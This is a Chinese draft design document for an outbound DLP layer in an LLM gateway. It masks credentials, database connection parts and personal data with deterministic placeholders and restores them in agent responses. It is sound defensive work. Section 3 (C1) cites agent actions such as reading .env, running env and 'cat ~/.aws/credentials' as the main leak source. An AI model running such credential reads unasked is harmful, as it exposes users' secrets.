# 出站敏感信息脱敏（Outbound DLP）设计

> 状态：草案（Draft），待评审
> 撰写日期：2026-12-05
> 代码基线：`main` @ `55662ecf`（文中所有 `file:line` 引用以此为准）
> 范围：代理请求出站脱敏、响应占位符还原、规则引擎、规则配置分层与运维

---

## 0. 摘要

网关在把请求转发给上游供应商之前，识别其中的凭据、数据库连接信息、个人信息与自定义敏感词，替换为确定性占位符；对 agent 流量在响应返回客户端前把占位符还原为原值。

决定方案形状的三条结论：

1. **脱敏点必须是唯一的出站咽喉**，即 forwarder 序列化请求体之前的最后一步，并在发出前校验“本次已经过 DLP”。只在 guard 链改一次 `session.request.message` 会漏掉 `count_tokens`、`responses/compact`、Langfuse、工作总结等出站路径（见 §2.4）。
2. **对 Claude Code / Codex 等 agent 流量必须可逆**。单向脱敏会让模型拿着占位符去调用 Write / Edit / Bash，把占位符写进用户文件或执行失败（见 §3 C2）。
3. **占位符必须确定且跨轮字节稳定**。否则每轮历史前缀都变化，prompt cache 全部失效，成本成倍上升（见 §3 C3）。

规则维护采用三层模型：解析引擎在代码中、受测试保护；参数在管理界面中调整；自定义正则在界面中编写，但必须带样例、通过基准测试、先经影子模式（见 §8）。

---

## 1. 目标与非目标

### 1.1 目标

- 在请求离开网关前替换敏感值：凭据（API key、Token、私钥、带密码的连接串）、数据库连接信息（密码、主机、用户名、库名）、个人信息（P2）、自定义词典。
- 对 agent 流量在响应中还原占位符，保证工具调用可执行、文件不被写坏。
- 不破坏协议不变量：prompt cache 前缀、thinking 签名、tool call id、加密推理内容。
- 规则分层可配置：会变的参数在界面维护，引擎逻辑走代码与测试。
- 全程审计，但审计与日志中不出现命中原值。

### 1.2 非目标

- 不承诺识别全部敏感信息。姓名、地址、自由文本中的业务机密、图片与 PDF 内容超出规则检测能力。本功能定位为“尽力识别 + 全程审计”，对外不得表述为“已脱敏即安全”。
- 不防御网关管理员。管理员本就能看到全部流量；静态存储脱敏仅作为可选项（`maskAtRest`）。
- 不替代源头治理。客户端侧的读取限制（见 §16.1）是第一道防线，DLP 是第二道。

---

## 2. 威胁模型

### 2.1 保护对象

| 类别 | 示例 | 敏感度 |
|---|---|---|
| 凭据 | 云厂商 / 代码托管 / 支付 / 模型厂商的 key，JWT，PEM 私钥 | 最高 |
| 数据库连接信息 | 密码、主机、用户名、库名（见 §6.5） | 高（密码为最高） |
| 个人信息（P2） | 手机号、身份证、银行卡、统一社会信用代码、邮箱、IP | 高 |
| 自定义敏感词 | 项目代号、内网域名、客户名称 | 由管理员定义 |

### 2.2 对手

- **主要对手：半可信上游。** 尤其是会留存流量的第三方中转站，及其日志、训练数据流向。
- **次要对手：外部可观测服务。** 例如 Langfuse。
- **不在防御范围：** 网关管理员；已经攻破网关进程的攻击者。

### 2.3 数据流与信任边界

```
client ──▶ claude-code-hub（可信）
            ├─[边界]─▶ 上游供应商（HTTP / Responses WebSocket / count_tokens / compact）
            ├─[边界]─▶ Langfuse
            ├─[边界]─▶ 工作总结任务调用的 LLM
            ├─[边界]─▶ MCP 透传服务（minimax / GLM）
            └─[静态存储]─▶ Redis 会话快照；PG 的 request_io_log、replay_payloads、message_request
```

### 2.4 出站路径清单

| 出站路径 | 现状 | 位置 | 覆盖期 |
|---|---|---|---|
| 标准 JSON 请求 | `applyFinal` 之后 `JSON.stringify` | `src/app/v1/_lib/proxy/forwarder.ts:3843-3863` | P1 |
| Gemini 分支 | 单独序列化 | `forwarder.ts:3456-3463` | P1 |
| 图片 multipart 分支 | logical body 同步回 multipart | `forwarder.ts:3775-3797` | P1（仅文本字段；图片二进制无法脱敏，见 §5） |
| raw passthrough（`count_tokens`、`responses/compact`） | 原始 buffer 直接转发，绕过全部过滤器 | `forwarder.ts:3756-3762`；`endpoint-policy.ts:52-54` | P1 |
| Responses WebSocket 上游 | 复用已序列化的 `requestBody` | `forwarder.ts:4158-4166` | P1（随咽喉自动覆盖） |
| 客户端 WebSocket 入口 | `server.js` 转为内部 HTTP `POST /v1/responses`，走同一条 pipeline | `server.js` | P1（随咽喉自动覆盖） |
| fake-streaming | 内部调用 `ProxyForwarder.send` | `src/app/v1/_lib/proxy/fake-streaming/proxy-integration.ts:153` | P1（随咽喉自动覆盖） |
| Langfuse | 发送 `request.message`、`request.log` 原文 | `src/lib/langfuse/emit-proxy-trace.ts:66-94` | P1 |
| 每日工作总结 | io-log 中的用户输入原文拼入 prompt 发给 LLM | `src/jobs/daily-work-summary.ts:127-136` | P2 |
| 周期工作总结 | 同类任务，同样使用 internal-llm | `src/jobs/period-work-summary.ts`（细节待核） | P2 |
| MCP 透传 | 工具入参发往第三方 | `src/app/v1/_lib/proxy/mcp-passthrough-handler.ts` | P2 |
| 静态存储：会话快照 | 在任何过滤之前把原文写入 Redis | `src/app/v1/_lib/proxy/session-guard.ts:240-295` | P2（可选 `maskAtRest`） |
| 静态存储：`request_io_log`、`replay_payloads` | 见 §12 | — | P2 |

---

## 3. 关键约束

以下事实直接决定了设计形状。

**C1：最大的泄露源是 `tool_result`，而不是用户手打的文字。**
agent 读取 `.env`、执行 `env`、`cat ~/.aws/credentials`、打印数据库报错，结果都进入 `tool_result` / `function_call_output`。现有的 `src/lib/message-extractor.ts` 不能复用：
- 只取 `role=user` 的消息（`:85`）。
- 块的 `content` 为数组时取不到（`:39`）。
- Responses API 的 `function_call_output` 没有 role，整条被跳过（`:123`）。

**C2：只脱敏不还原，会写坏用户文件。**
模型读 `.env` 时看到的是占位符，随后调用 Write 工具重写该文件，真实密钥就被占位符覆盖。必须在 `tool_use` 入参回到客户端前还原。

**C3：prompt cache 要求确定性与跨轮字节稳定。**
同一个值每次都必须得到同一个占位符；模型输出被还原后，下一轮随历史回传时必须替换回同一个占位符（§6.1 已知值层负责保证）。

**C4：绝不修改 thinking。**
`thinking`、`redacted_thinking` 及其 `signature` 被上游校验，修改后上游会返回签名错误。仓库已有 `src/app/v1/_lib/proxy/thinking-signature-rectifier.ts` 处理 `invalid_signature_in_thinking_block`，可作佐证。Responses 的 `reasoning.encrypted_content` 同理。

**C5：两个现有能力不可直接复用。**
- `sensitive-word-guard` 把 `matchedText` 写进日志和数据库（`src/app/v1/_lib/proxy/sensitive-word-guard.ts:57,100-104`），出错时直接放行（`:73`）。照搬会把敏感值再存一份，也违背 §9 的出错即拒绝。
- `request-filter-engine` 的 `deepReplace` 会遍历整个 body 的所有字符串（`src/lib/request-filter-engine.ts:890-917`），会改到 thinking、各种 id 和图片 base64。

**C6：raw passthrough 端点绕过全部过滤器。**
`count_tokens` 和 `responses/compact` 都携带完整对话历史，见 §2.4。

---

## 4. 总体架构：扫描、脱敏、还原

```
Guard 链：
  ... session → warmup → requestFilter → [dlpScan] → replayAttach → rateLimit → provider ...
                                            │ 只检测，不改写
                                            │ 命中 block 规则时直接拒绝（不计费，不落原值）
                                            │ P3：检测到高敏内容时只允许路由到可信分组

Forwarder（每次发往上游前）：
  provider overrides → applyFinal → [applyOutboundDlp] → serialize → 发出前校验 → 上游
                                            │ 唯一的出站咽喉
                                            │ 按当前供应商的策略，对 body 副本脱敏

Response：
  上游 → Gemini 格式转换 / ResponseFixer / 用量解析 / replay 缓存 → [DlpRestorer] → client
                                            │ 位于最后一步
                                            │ 只还原正文和工具调用参数
```

### 4.1 扫描（`dlpScan` guard）

- 插入 `CHAT_PIPELINE`（`src/app/v1/_lib/proxy/guard-pipeline.ts:210-228`），位置在 `requestFilter` 之后、`replayAttach` 之前。此时会话已建立，管理员配置的过滤器已生效，且尚未计费。
- 职责：
  - 执行 `block` 动作：返回 400，`message_request.blockedBy = "dlp"`，`blockedReason` 只记录规则 id、实体类型和字段路径，不记原值。
  - P3：可信路由约束。
  - 把检测结果缓存到 `session.dlpScan`，供 forwarder 复用。
- raw passthrough 的 pipeline（`RAW_PASSTHROUGH_PIPELINE`、`RAW_SAFE_SESSION_PIPELINE`）不插入扫描，但仍由 forwarder 咽喉脱敏。

### 4.2 脱敏（出站咽喉）

- 把四个序列化分支（标准、Gemini、multipart、raw passthrough）合并为一个 `serializeOutboundBody(session, provider, body, headers)`。DLP 位于 `applyFinal` 之后、`JSON.stringify` 之前，即最后一次改写。
- raw passthrough 在 `dlpMode=enforce` 时改为“解析 → 脱敏 → 重新序列化”，放弃逐字节保真，由 `rawPassthroughMode` 控制（`mask` / `block` / `bypass`）。
- `session.request.message` 保持原文。重试、hedge、切换供应商时，每次发送都对副本重新脱敏；结果确定，因此一致。同一请求内策略相同的多次发送复用同一份结果（以策略指纹为 key）。
- `session.forwardedRequestBody` 自然就是脱敏后的版本，与现有的 before / after 快照语义吻合。
- **发出前校验：** `serializeOutboundBody` 返回 `{ body, dlpStamp }`，真正发出请求处（HTTP fetch 与 WebSocket send）检查戳记。`dlpMode=enforce` 时若戳记缺失，按 bug 处理，拒绝发送。这样今后新增的序列化分支无法静默绕过 DLP。

### 4.3 还原（`DlpRestorer`）

- 位于响应处理链的最后一步，在 Gemini 格式转换、ResponseFixer、用量解析、假 200 检测、replay 缓存之后。
- 结果：会话响应体、io-log、replay 缓存存下的都是上游原样的脱敏版本，静态存储顺带受益。replay 命中时在返回时再还原。
- `[待核]`：replay 缓存在链中的接入点（`src/app/v1/_lib/proxy/response-handler.ts:2820`），以及 replay 身份是否限定在同一个 key 内。若可跨 key 命中，由于占位符按 key 生成，还原会失败，内容保持占位符，属于安全方向的失败。

---

## 5. 字段遍历器：按格式只改指定字段

不遍历整个 body，按客户端格式（Claude Messages、OpenAI Chat、Responses、Gemini）分别实现遍历器。未知格式回退到通用遍历：遍历全部字符串，但跳过下表“绝不碰”中的键。

| 脱敏 | 绝不碰 |
|---|---|
| `system` / `instructions` 文本、消息文本 | `thinking`、`redacted_thinking` 及其 `signature` |
| `tool_result` 与 `function_call_output` 的内容（含数组形式） | `reasoning.encrypted_content` |
| `tool_use.input` 中的字符串叶子；OpenAI 的 `function.arguments`（在原始 JSON 字符串上做文本替换，未命中则保持原字节） | `tool_use_id`、`call_id`、`id`、`model`、`metadata`、`cache_control` |
| 图片生成接口的 `prompt` | 图片、文件的 base64 数据：无法脱敏，由 `unmaskableContent`（`allow` / `block`）决定，默认 `allow` 并记审计 |
| Gemini 的 `contents[].parts[].text`、`functionCall.args`、`functionResponse.response`、`systemInstruction` | `tools` 定义（默认不碰，可配置） |

注意：在 `function.arguments` 这类 JSON 编码字符串中，原值是转义后的形式（例如 PEM 中的 `\n` 写作 `\\n`），检测器需能识别转义形式。

---

## 6. 检测引擎

### 6.1 三层检测

1. **已知值层（P2）：** 本会话映射中已有的值，用 Aho-Corasick 做精确匹配，保证跨轮一致（C3）。
2. **内置规则包：** 凭据（§6.4）、数据库连接信息（§6.5）、个人信息（§6.6，P2）。
3. **自定义规则：** 词典（字面量，Aho-Corasick）；自定义正则（P2，带护栏，见 §8.3）。

在单个请求内还有一层**值传播**：结构化检测器识别出的“强值”会在同一请求的全文中再替换一次（见 §6.5.4）。

### 6.2 优先级与重叠

- 每个命中区间带优先级：结构化检测器 30-20 > 通用模式 > 值传播 10。
- 重叠时取优先级高者，同优先级取更长者。用占用位图实现，复杂度为 O(命中总长)。原型中最初的线性扫描是 O(n²)，见附录 A.3。
- 结构化检测器优先于通用检测器，因此 URI 中的 `user@host` 不会被 email 检测器重复识别。
- 替换时一次性拼接输出，不得逐个命中区间重建字符串（原型中该写法同样是 O(n²)）。

### 6.3 硬约束：每个检测器必须声明预筛关键字

- 检测器先做廉价的字面量预筛（`indexOf`、逐行关键字、Aho-Corasick），命中后才运行正则。做法参考 gitleaks 规则的 `keywords` 字段。
- 实测数据：原型去掉预筛时 0.8 MB 耗时约 4 秒；加上预筛和位图后，真实代码语料约 29 ms（附录 A.2）。
- 内置检测器在代码评审中检查此项；自定义正则在界面中把预筛关键字设为必填（§8.3）。

### 6.4 内置规则包：凭据（P1）

- 云厂商、代码托管、聊天平台、模型厂商、支付平台等的 key 格式；JWT；PEM 私钥块（需兼容转义换行）；`key=value` 形式的密码。
- 规则来源可参考 gitleaks 的规则集（需核对其许可证后再引入）。
- 带校验能降低误报的就加校验。
- 高熵字符串检测默认关闭：代码中 SHA、UUID、base64 很多，误报过高。

### 6.5 内置规则包：数据库连接信息（P1）

#### 6.5.1 部件级替换

整串替换会让模型连“这是 Postgres、端口 5432”都看不出；部件级替换保留结构，模型仍能分析连接问题、编写配置。

| 部件 | 占位符类型 | 默认 | 豁免 |
|---|---|---|---|
| 密码 | `SECRET` | 必脱 | 模板引用（`${VAR}`、`$VAR`、`{{...}}`、`<...>`、`%(x)s`、`***`）；代码引用（`process.env.X`、含 `(` 的表达式）；占位值清单 |
| 主机 | `DBHOST` | 脱 | 环回地址（localhost、127.x、::1、0.0.0.0、host.docker.internal）；不带点的单标签名（docker 服务名，如 `redis`、`postgres`） |
| 用户名 | `DBUSER` | 脱 | 常见默认账号（root、admin、postgres、sa、mysql 等，可配置） |
| 库名 | `DBNAME` | 脱（可关） | 纯数字（如 redis 的 `/0`）；长度小于 2 |
| 端口、scheme、`sslmode` / `replicaSet` 等非凭据参数 | — | 保留 | — |

`${VAR:-默认值}` 的处理：只脱默认值部分，变量引用本身保留。

原型输出示例（HMAC 使用测试 key）：

```
DSN=postgres://DLP_DBUSER_38da0d5d:DLP_SECRET_ddbb96a3@DLP_DBHOST_6f5f6934:5432/DLP_DBNAME_2b61e1bb
PGPASSWORD=DLP_SECRET_4100597a psql -h DLP_DBHOST_6f5f6934 -U DLP_DBUSER_38da0d5d -d DLP_DBNAME_2b61e1bb -p 5432
```

同一主机在 URI、CLI、libpq 写法中得到同一个占位符。

#### 6.5.2 覆盖矩阵

| 写法 | 示例 | 优先级 | 状态 |
|---|---|---|---|
| URI（24 种 scheme，含 SQLAlchemy 的 `+driver`、多主机、百分号编码、IPv6） | `postgres://`、`mongodb+srv://`、`redis://:pw@` | 30 | P1，原型已验证 |
| JDBC | `jdbc:mysql://…?user=&password=`；`jdbc:sqlserver://…;user=;password=` | 30 | P1，原型已验证 |
| ADO.NET / ODBC | `Server=tcp:x,1433;Initial Catalog=;User ID=;Password=;` | 28 | P1，原型已验证 |
| libpq 关键字串 | `host=… dbname=… user=… password=…` | 27 | P1，原型已验证 |
| 命令行 | `mysql -p密码`、`psql -U/-d`、`redis-cli -a`、`sqlcmd -S/-U/-P`、`mongosh --password` | 25 | P1，原型已验证 |
| SQL 语句 | `WITH PASSWORD '…'`、`IDENTIFIED BY '…'`、`PASSWORD = '…'` | 24 | P1，原型已验证 |
| k8s env 列表 | `- name: DB_PASSWORD` 后接 `value: …` | 22 | P1，原型已验证 |
| env、dotenv、compose、properties、YAML、TOML | `DB_HOST=`、`PGPASSWORD=`、`spring.datasource.password=` | 20 | P1，原型已验证 |
| JSON、Python dict | Django 的 `DATABASES`、`appsettings.json` | 20 | P1，原型已验证 |
| 普通键名（host、user、`NAME`） | 仅在行首、且附近有数据库锚点时生效 | 15 | P1，原型已验证 |
| 值传播 | 同一请求内的错误日志、正文 | 10 | P1，原型已验证 |
| Oracle TNS 描述符、EZConnect | `user/pass@//host:1521/svc` | — | P2 |
| Go MySQL DSN | `user:pass@tcp(host:3306)/db` | — | P2 |
| XML property | `<property name="password" value="…"/>` | — | P2 |
| `.pgpass` 行 | `host:port:db:user:password`，需要文件上下文才能避免误报 | — | P2 |

#### 6.5.3 规则要点

以下每条都对应原型中发现的一个缺陷或误报（附录 A.3）。

1. **键名词表。** 有三类键：
   - 密码类：键以 `pass|passwd|password|pwd|secret` 结尾，且前面是分隔符；另加 `PGPASSWORD`、`MYSQL_PWD` 等显式名单。这样避免把 `BYPASS=true` 识别成密码。
   - 数据库限定的主机、用户、库名：键形如 `(db|database|pg|postgres(ql)?|mysql|mariadb|mongo(db)?|redis|mssql|sqlserver|oracle|clickhouse|datasource|jdbc)[._-]?(host|user|name|…)`。`DB_POOL_MAX`、`DB_PORT` 不命中。
   - 普通键（host、hostname、server、user、username、database、dbname，以及大写的 `NAME`）：仅当键在行首，且前后 6 行内有数据库锚点时才生效。锚点包括数据库 scheme、数据库限定键、`DATABASES`、`ENGINE …postgres`、`[client]` 节等。`NAME` 区分大小写，以免误伤 k8s 的 `name:`。
2. **`${` 后面的不是键。** 原型曾把 `${DB_USER:-postgres}` 误识别为 `DB_USER:` 键值对。
3. **SQL 规则不得匹配 `"PASSWORD": "`。** 原型曾把 `": "` 当作密码值，导致 Django 配置被改坏。修正方式：`PASSWORD` 后不得紧跟引号。
4. **命令行参数按工具区分语义。** `psql -p` 是端口，`mysql -p` 是密码且必须紧贴；`-pXXX` 与 `-p` 单独出现（交互提示）要区分。
5. **ADO.NET 主机值**要剥离 `tcp:` / `np:` 前缀、`,端口` 和 `\实例名` 后缀。
6. **URI 用户信息**按“不在 `${}` 内的第一个冒号”切分用户名和密码，按查询串之前最后一个 `@` 切分主机。

#### 6.5.4 值传播

- 结构化检测器识别出的值，会在同一请求的全文中再替换一次。例如 `.env` 中识别出的主机和密码，出现在后面的错误日志、正文中时也一并替换。百分号编码的值同时传播其解码形式。
- 匹配要求词边界：两侧都不是 `[A-Za-z0-9_]`。因此用户名 `kestrel` 不会命中 `claude-code-hub`。
- **只传播强值。** 原型曾因示例密码恰好是 `postgres`，把 `image: postgres:18`、`postgres://` 的 scheme 都换掉了。传播条件：

| 类型 | 传播条件（默认，可配置） |
|---|---|
| `SECRET` | 长度 ≥ 8 且含至少 2 类字符（小写、大写、数字、符号） |
| `DBHOST` | IPv4，或含点且长度 ≥ 6 |
| `DBUSER` | 长度 ≥ 6 且含数字、下划线等非字母字符 |
| `DBNAME` | 不传播 |

- 弱值仍在结构位置被替换，只是不传播到正文。这是有意的取舍，见 §16。

### 6.6 内置规则包：个人信息（P2）

手机号、身份证（校验位）、银行卡（Luhn 校验）、统一社会信用代码（校验位）、邮箱、IP（可选只脱非私网地址）。均带校验，以压低误报。

---

## 7. 占位符与还原

### 7.1 格式

`<PREFIX>_<TYPE>_<hex>`，默认形如 `DLP_SECRET_7f3a9c2e`。

- 形似标识符，放在代码、shell、JSON 字符串里都不破坏语法；模型倾向于原样照抄。
- `TYPE` 取值：`SECRET`、`DBHOST`、`DBUSER`、`DBNAME`、`EMAIL`、`PHONE`、`IDCARD`、`BANKCARD`、`IP`、`CUSTOM`。类型粒度较粗，只给模型必要的语义。
- hex 固定 8 位，因此紧贴 `:`、`@` 等字符时也能被准确切出。
- `PREFIX` 可配置，但修改它等同于让所有缓存失效。

### 7.2 生成

```
hex = HMAC-SHA256(K_hmac, scopeKeyId ‖ type ‖ value)[0..8)
```

- 用 HMAC 而不是普通哈希：手机号这类可能取值很少的数据，普通哈希可被上游穷举反推。
- 加入 `scopeKeyId`：不同租户的同一个值得到不同占位符，上游无法跨租户关联。
- 碰撞：32 位，单个会话内碰撞概率可忽略。映射表写入时若发现同一占位符对应不同值，后者扩展为 12 位 hex，并记审计。
- 密钥：环境变量 `DLP_MASTER_KEY`（32 字节，base64），通过 HKDF 派生出 `K_hmac` 与 `K_vault`。轮换时设置 `DLP_MASTER_KEY_PREVIOUS`，在会话映射 TTL 内仍可解密旧数据。注意：轮换 `K_hmac` 会让 prompt cache 整体失效一次。

### 7.3 映射表

| 映射 | 存放 | 用途 | 期次 |
|---|---|---|---|
| 请求映射 | 内存 `session.dlpContext`，绝不写日志 | Messages / Chat 每次回传完整历史，模型能见到的占位符都在本请求映射内，还原不依赖 Redis | P1 |
| 会话映射 | Redis `dlp:sv:{keyId}:{sessionId}`，值用 AES-256-GCM（`K_vault`）加密，TTL 滑动（默认 24 小时） | Responses `previous_response_id`（历史不回传）时的还原；§6.1 已知值层 | P2 |

### 7.4 还原范围与安全约束

- **还原：** 模型输出的正文；工具调用参数（`tool_use.input`、`function_call.arguments`、`input_json_delta`）。
- **不还原：** `thinking`、`redacted_thinking`、Responses 的 reasoning 摘要与加密内容。原因见 C4，统一规则是推理类内容一律不还原。
- **只还原映射中存在的占位符。** 范围限于本请求映射加本会话映射。其他 key 伪造的占位符查不到，原样保留，不会泄露任何值。
- **无法还原的占位符**（模型改了大小写、截断等）：原样保留并记审计 `unresolved`。可选严格模式：遇到时中止响应。

### 7.5 流式还原

- 每个输出通道维护一个暂存缓冲：

| 协议 | 通道键 | 字段 | 结束事件 |
|---|---|---|---|
| Anthropic | `content_block` 的 `index` | `text_delta.text`；`input_json_delta.partial_json` | `content_block_stop` |
| OpenAI Chat | `choices[i]`，以及 `tool_calls[j]` | `delta.content`；`function.arguments` | 带 `finish_reason` 的 chunk |
| Responses | `output_index` + `content_index` | `response.output_text.delta`；`response.function_call_arguments.delta` | 对应的 `*.done` 事件 |

- 算法：
  1. 把当前片段拼到缓冲后面。
  2. 若结尾的一段可能是占位符的开头，就扣下这一段（最多约 32 个字符）。
  3. 其余部分还原后发出。
  4. 下一片段到来时与扣下的部分拼起来，回到第 1 步。
  5. 通道结束前，补发一个 delta，把扣下的部分发出。
- `partial_json` / `arguments` 这类 delta 本身是 JSON 片段，插入的还原值必须先做 JSON 转义。`text` 类 delta 在事件 JSON 重新序列化时自然转义，不需要手工处理。
- `*.done`、`response.completed`、`response.output_item.done` 等事件携带完整内容，按非流式方式整体还原，且必须与流式结果一致。
- 非流式响应：解析 JSON 后按 §5 的对应字段还原。

### 7.6 不可逆模式

`[REDACTED_EMAIL]`，或部分打码（如 `138****5678`）。只建议用于纯对话类客户端；在 agent 流量上启用会触发 C2 的风险，配置界面需明确提示。

---

## 8. 规则配置分层

### 8.1 三层模型

| 层 | 内容 | 在哪改 | 怎么把关 |
|---|---|---|---|
| **L1 引擎** | 各类解析器、重叠判断、值传播、占位符生成、流式还原、字段遍历器 | 代码 | PR + golden 样例 + 性能基准 + 误报语料 |
| **L2 参数** | 检测器开关、部件开关、动作、豁免名单、自定义前缀、阈值、作用范围 | 管理界面 | schema 校验（zod）；参数改错了不会破坏请求结构，也不会拖慢性能 |
| **L3 自定义规则** | 词典（字面量）、自定义正则 | 管理界面，带护栏 | 见 §8.3 |

为什么不把全部规则交给界面：

- 界面保存后规则几秒内就在所有实例生效（热加载，§8.7），改错时没有测试拦截。
- 原型发现的 4 个缺陷都属于界面校验发现不了的类型（附录 A.3）。
- 现有的 `safe-regex` 校验两头都错（附录 A.4）：有问题的规则放行了，正常规则反被拒绝。

### 8.2 L2 参数清单

全局参数存于 `system_settings`：新增 `dlp_mode`（text）与 `dlp_config`（jsonb）两列，沿用 `enableResponseFixer` + `responseFixerConfig` 的组织方式。内置检测器的覆盖项存于 `dlp_rules`（§8.8）。

| 参数 | 类型 | 默认 | 说明 |
|---|---|---|---|
| `dlpMode` | `off` \| `audit` \| `enforce` | `off` | `audit` 只检测、记录，不改写 |
| `restoreResponses` | boolean | `true` | 关闭时等同不可逆模式 |
| `failMode` | `closed` \| `open` | `closed` | 见 §9 |
| `rawPassthroughMode` | `mask` \| `block` \| `bypass` | `mask` | 见 §4.2 |
| `unmaskableContent` | `allow` \| `block` | `allow` | 图片、文件二进制无法脱敏时的处理 |
| `telemetryMasked` | boolean | `true` | Langfuse 只发送脱敏后的版本 |
| `maskAtRest` | boolean | `false` | 会话调试快照也存脱敏版本（P2） |
| `placeholderPrefix` | string | `DLP` | 修改会使缓存整体失效 |
| `injectPlaceholderHint` | boolean | `false` | 在 system 末尾追加固定提示，要求模型原样照抄占位符；视 `unresolved` 比例再决定是否开启 |
| `vaultTtlSeconds` | int | `86400` | 会话映射 TTL（P2） |
| `propagation.secretMinLength` / `secretMinClasses` / `userMinLength` | int | 8 / 2 / 6 | §6.5.4 |
| `db.maskComponents` | `{password, host, user, dbname}` | 全 `true` | 部件开关；密码不建议关闭 |
| `db.commonUsers` | string[] | root、admin、postgres、sa、mysql、user、test、default、guest | 不脱的默认账号 |
| `db.placeholderValues` | string[] | password、changeme、your_password、db、dbname 等 | 文档示例值，不脱 |
| `db.hostAllowlist` | string[] | `[]` | 公开文档主机等，不脱 |
| `db.extraKeyPrefixes` | string[] | `[]` | 贵司变量前缀（如 `ACME_PG`），按字面量处理、自动转义后并入键名词表 |
| `db.extraSchemes` | string[] | `[]` | 额外的数据库 scheme |
| `db.anchorWindowLines` | int | `6` | 普通键名的锚点窗口 |
| `db.keepCloudHostSuffix` | boolean | `false` | P3：保留 `.rds.amazonaws.com` 等后缀 |
| `budget.scanMsPerMb` | int | 待基准测试后确定 | 超出时按 §8.6 处理 |

### 8.3 L3 自定义规则的护栏

以行为测试取代 `safe-regex` 作为唯一关卡。

1. **必填项：**
   - 预筛关键字（字面量，至少一个）。
   - 替换哪个捕获组（默认第 1 组；只替换该组，周围结构不动）。
   - 实体类型；动作。
2. **必填样例：** 至少一条正例（写明期望输出）和一条反例（期望原样不变）。保存时自动执行，不通过就不能保存，相当于把 golden 测试搬进了界面。
3. **保存时的性能与误报检测：**
   - 在 `worker_threads` 中执行，带超时，超时后终止 worker，防止校验过程本身被 ReDoS 拖住。
   - 对内置的代码语料（随应用发布）跑一遍：超过耗时阈值，或在正常代码上命中过多，就拒绝保存。
   - 结果写入规则的 `lastBenchmark`。
4. **运行时引擎：** 自定义正则复用敏感词修复中的分流编译（`compileSensitiveWordRegex`，见附录 B.1）：回溯安全的形态走回溯引擎，其余走 V8 线性引擎。不需要新依赖。线性引擎的约束（不支持 `i` 和前瞻，有界重复上限为 16，对普通模式慢约 100 倍，耗时与模式规模成正比）见附录 B.1。RE2 作为备选（待决 D-8）。
5. **词典规则**为字面量，没有回溯风险；只需校验条目长度与数量上限。

### 8.4 规则生命周期

```
draft ──▶ shadow ──▶ enforce
  ▲          │           │
  └──────────┴── 回滚 ◀──┘
```

- `draft`：只在测试台中生效。
- `shadow`：对真实流量执行检测，只记录、不改写。默认至少观察 24 小时，可手动提前（待决 D-9）。
- `enforce`：正式改写。
- 影子模式默认只记录：命中次数、实体类型、字段路径（如 `messages[3].content[1].tool_result`）、命中长度。“脱敏后上下文片段”为可选项，片段中所有已识别的值都替换为占位符，只存 Redis 且 TTL 24 小时，仅管理员可见。

### 8.5 版本、审计、回滚

- 每次保存在 `dlp_rule_versions` 中生成一个版本快照，可一键回滚到任意版本。
- 增删改、状态切换、回滚都写入现有的 `audit_log` 表（`src/drizzle/schema.ts:1352`），记录操作人与变更摘要。规则内容按原样记录：正则和词典是管理员写的配置，不是命中的敏感值。

### 8.6 运行时熔断

- 按规则统计滚动耗时。单条规则在时间窗内多次超出预算时：
  - L3 自定义规则：自动降为 `shadow`，通过现有通知系统（`src/lib/notification`）告警。
  - L1 内置规则：不自动降级（已经过基准测试），只告警。
- 降级期间相应内容不再被脱敏，因此同时受 `failMode` 约束：`closed` 时，若被降级的规则命中了本请求，可选直接拒绝请求（配置项 `breakerAction: demote | failClosed`，默认 `demote`）。

### 8.7 热加载

- 沿用 `request-filter-engine.ts:294-328` 的模式：本地 `eventEmitter`（`dlpRulesUpdated`）加 Redis pub/sub（`CHANNEL_DLP_RULES_UPDATED`）。快照整体同步替换，请求读到的永远是某个完整一致的版本。
- 由生效配置的哈希得到 `rulesetVersion`，它同时是段级缓存 key 的一部分。`rulesetVersion` 变化时记录日志，提示“预计 prompt cache 会失效一次”。

### 8.8 数据模型

`dlp_rules`：

| 列 | 类型 | 说明 |
|---|---|---|
| `id` | serial | |
| `name`、`description` | varchar、text | |
| `kind` | `builtin` \| `dictionary` \| `regex` | |
| `builtin_id` | varchar，可空 | 例如 `db.uri`、`db.ado`、`secret.pem`；仅 `builtin` |
| `params` | jsonb | 内置检测器的参数覆盖 |
| `pattern`、`capture_group`、`flags` | text、int、varchar | 仅 `regex`；`g` 强制加上，`flags` 只允许 `i`、`m` |
| `terms` | text[] | 仅 `dictionary` |
| `keywords` | text[] | 预筛关键字；`regex` 必填 |
| `entity_type` | varchar | §7.1 的 TYPE |
| `action` | `reversible` \| `redact` \| `partial` \| `block` \| `audit` | |
| `status` | `draft` \| `shadow` \| `enforce` | |
| `priority` | int | |
| `binding_type`、`provider_ids`、`group_tags` | 与 `request_filters` 一致 | P1 只用 `global`；P3 启用其余 |
| `test_cases` | jsonb | `[{ input, expect: "masked" \| "untouched", expectedOutput? }]` |
| `last_benchmark` | jsonb | `{ msPerMb, corpusHits, at }` |
| `version` | int | |
| `is_enabled` | boolean | |
| `created_by`、`updated_by`、`created_at`、`updated_at` | | |

`dlp_rule_versions`：`id`、`rule_id`、`version`、`snapshot jsonb`、`changed_by`、`changed_at`、`change_note`。

**内置检测器不入库种子数据。** 检测器在代码中注册，`dlp_rules` 中 `kind=builtin` 的行只保存覆盖项（开关、动作、状态、参数），没有对应行即为代码默认值。这样内置规则始终与代码版本绑定，界面碰不到它们的正则。

**迁移：** 修改 `src/drizzle/schema.ts` 后执行 `bun run db:generate`，编号由 Drizzle 自动分配（撰写时 journal 末尾为 `10006`，CLAUDE.md 中“末尾为 10005”的描述已过时）。

### 8.9 管理 API

沿用 `src/app/api/v1/resources/request-filters` 的结构，全部接口写入 OpenAPI 文档，均需管理员权限。

| 方法与路径 | 说明 |
|---|---|
| `GET/POST /api/v1/resources/dlp-rules`，`GET/PATCH/DELETE /api/v1/resources/dlp-rules/{id}` | 增删改查；保存时执行 §8.3 的护栏 |
| `GET /api/v1/resources/dlp-rules/{id}/versions`，`POST .../rollback` | 版本与回滚 |
| `POST /api/v1/resources/dlp-rules/{id}/status` | 生命周期切换 |
| `GET /api/v1/dlp/builtins` | 内置检测器列表及其参数 schema（供界面生成表单） |
| `POST /api/v1/dlp/dry-run` | 测试台接口：输入文本或请求 JSON 及格式，返回命中区间、规则 id、脱敏结果、还原结果、耗时。**该接口的请求体不得写日志**，响应设置 `Cache-Control: no-store` |
| `GET /api/v1/dlp/stats` | 按规则统计命中与耗时 |
| `POST /api/v1/dlp/import`，`GET /api/v1/dlp/export` | 规则包导入导出（JSON）；导入的规则一律进入 `draft` |

